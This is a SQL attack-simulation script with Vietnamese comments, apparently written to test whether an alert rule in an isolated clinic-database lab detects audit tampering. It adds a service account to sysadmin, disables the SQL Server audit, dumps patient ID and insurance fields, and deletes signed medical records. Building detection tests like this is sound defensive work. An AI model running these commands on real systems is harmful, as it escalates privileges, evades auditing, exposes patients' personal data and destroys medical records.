-- variant_disable_audit_first.sql  (bien the SC3, chi dung o lan thu danh gia)
-- Kich ban 3 theo thu tu khac: tat audit truoc roi moi doc/xoa benh an.
-- Lab co lap. MITRE: T1562.001 (truoc), T1005/T1485 (sau).
--
-- Y nghia (truong hop tan cong doi thu tu/dien bien khac):
--   Ke tan cong co the tat audit ngay dau de "bit mat" truoc khi pha hoai. Bien the nay chung minh:
--   chinh lenh tat audit da sinh 33205 STATE=OFF -> SC3-V4 bat CRITICAL ngay, khong co whitelist cho ai.
--   Vay tat audit truoc khong tao diem mu: no kich hoat canh bao nghiem trong nhat. Sau khi audit OFF,
--   cac buoc DELETE/doc khong con sinh 33205 (dung nhu ke tan cong muon) - nhung da bi phat hien o buoc tat.
--   Day la ly do SC3-V4 chot chan nhom pha hoai (doi role, tat audit, DELETE/DROP/TRUNCATE) khong whitelist.
--
-- Chi chay o lan thu danh gia, khong dung luc tune. Cach chay: guide §8.6.
-- Tien de: §7.4 da DROP sysadmin nen phai chay trong phien single-user (net start MSSQLSERVER /mSQLCMD) duoi chinh
--   SVC_HIS_Database (local admin = sysadmin tam thoi); file tu them minh vao sysadmin vinh vien o buoc P2 duoi.
-- Thu tu: P2 len sysadmin -> tat audit -> doc/xoa (doc/xoa khong con 33205). Hai moc VARIANT_P2 va VARIANT_AUDITOFF
--   tach rieng de khang dinh chinh lenh tat audit (khong phai lenh them role) sinh canh bao TP.

-- --- P2 (persistence): len sysadmin de du quyen tat audit + bypass DENY DELETE ---
SELECT SYSUTCDATETIME() AS VARIANT_P2_BatDau;
GO
ALTER SERVER ROLE [sysadmin] ADD MEMBER [CLINIC\SVC_HIS_Database];
GO
SELECT SYSUTCDATETIME() AS VARIANT_P2_KetThuc;
GO

-- Tach 2 khoang (them-role P2 vs tat-audit) cho moc khong the chong lan khi gan nhan.
--   Gan nhan dung --pad 5s (noi moi dau +-5s) -> 2 cua so cham nhau neu gap <= 2*pad = 10s.
--   Them do tre ghi 33205 (QUEUE_DELAY=1000ms). Chon gap 20s (> 2*pad + tre) de canh bao
--   tat-audit (SC3-VAR-AUDITOFF) khong the trum len moc ket thuc them-role (SC3-VAR-P2) -> moc 6b moi vung.
WAITFOR DELAY '00:00:20';
GO

-- --- B1: tat audit truoc (anti-forensics som). Chinh lenh nay sinh 33205 STATE=OFF -> SC3-V4 CRITICAL ---
SELECT SYSUTCDATETIME() AS VARIANT_AUDITOFF_BatDau;
GO
USE master;
GO
ALTER SERVER AUDIT [Audit_BaoVeDuLieuBenhAn_TT13] WITH (STATE = OFF);
GO
SELECT SYSUTCDATETIME() AS VARIANT_AUDITOFF_KetThuc;
GO

-- B2: doc hang loat + xoa benh an da ky. Luc nay audit da OFF nen khong sinh 33205 (dung y do tan cong).
--     Nhung hanh vi tat audit o B1 da bi bat. Day la bang chung chot chan khong whitelist cua V4.
SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen FROM HIS_ClinicDB.dbo.HoSoBenhAn;
GO
DELETE FROM HIS_ClinicDB.dbo.HoSoBenhAn WHERE DaKySoTT13 = 1;
GO
